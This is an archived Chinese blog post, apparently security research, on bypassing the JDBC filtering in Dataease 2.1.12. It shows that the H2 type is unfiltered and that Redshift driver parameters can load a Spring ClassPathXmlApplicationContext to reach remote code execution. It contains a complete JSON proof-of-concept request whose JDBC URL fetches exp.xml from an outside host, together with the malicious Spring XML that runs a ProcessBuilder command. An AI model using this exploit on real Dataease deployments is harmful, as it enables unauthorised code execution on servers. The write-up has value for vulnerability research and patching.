---
title: Dataease 最新版本 2.1.12 绕过思路
author: T4rn
blog_name: T4rn's blog
blog_url: https://hackerpoet.com/
source_url: https://hackerpoet.com/posts/dataease-2.1.12-bypass
published_at: '2026-04-14'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- 安全研究
- Java安全
summary: 分析 Dataease 2.1.12 版本中 H2 类型未过滤导致的 JDBC RCE 绕过
license: 版权归原作者所有
content_hash: sha256:19b633d3c10d16b8dfc2e4574cea92bab5aaa5f7427d885a50d58b257cc72d66
---

> **原文标题**：Dataease 最新版本 2.1.12 绕过思路
> **作者 / 博客**：T4rn（[T4rn's blog](https://hackerpoet.com/)）
> **原文链接**：<https://hackerpoet.com/posts/dataease-2.1.12-bypass>
> **发布日期**：2026-04-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> tips: 2025 年刚上班写的

### 思路

在上个版本的 patch 中

![](./images/01.webp)

在这里判断了必须有固定的开头，但其实还有个类没有做这个过滤

![](./images/02.webp)

就是 H2。那我们的思路就转变成了能不能利用 H2 做 type 类型，来指定 driver 进行 rce。

答案是可以的。

![](./images/03.webp)

在 redshift 里，可以看到他的过滤参数。这是因为

![](./images/04.webp)

他会接受一个类名和参数名来进行实例化。那我们可以使用 ClassPathXmlApplicationContext 构造恶意的 xml 进行 RCE。

### 踩坑点

![](./images/05.webp)

一开始我注意到 driver 驱动已经被直接变成 redshift 的驱动了，但是 conn 显示是 null 的。可以打个断点看看，他进去的却是

![](./images/06.webp)

H2 的 jdbc。这是因为

![](./images/07.webp)

首先在这里连接的时候，会要求传进来个 url 格式必须是 `jdbc:redshift`。那我们就可以按照原来的思路，因为 configuration 都是用 jackson 进行反序列化解析的，回显的 getJdbc 我们直接传入 jdbc 变量覆盖掉就好。

poc 如下：

```json
{
  "dataBase": "",
  "driver": "com.amazon.redshift.jdbc42.Driver",
  "jdbcUrl": "jdbc:redshift://127.0.0.1:6666/testdb;socketFactory=org.springframework.context.support.FileSystemXmlApplicationContext;socketFactoryArg=http://127.0.0.1:5525/exp.xml",
  "urlType": "jdbcUrl",
  "sshType": "password",
  "extraParams": "",
  "username": "",
  "password": "",
  "host": "",
  "authMethod": "",
  "port": 0,
  "initialPoolSize": 5,
  "minPoolSize": 5,
  "maxPoolSize": 5,
  "queryTimeout": 30,
  "connectionType": "sid",
  "jdbc": "jdbc:redshift://127.0.0.1:5432/test/?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://172.16.76.225:5525/exp.xml&"
}
```

恶意的 xml 如下：

```xml
<beans
    xmlns="http://www.springframework.org/schema/beans"
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
    xsi:schemaLocation="http://www.springframework.org/schema/beans
    http://www.springframework.org/schema/beans/spring-beans.xsd">
    <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">
        <constructor-arg>
            <list>
                <value>touch</value>
                <value>/tmp/rce</value>
            </list>
        </constructor-arg>
    </bean>
</beans>
```

能够成功接到请求

![](./images/08.webp)

成功 rce

![](./images/09.webp)
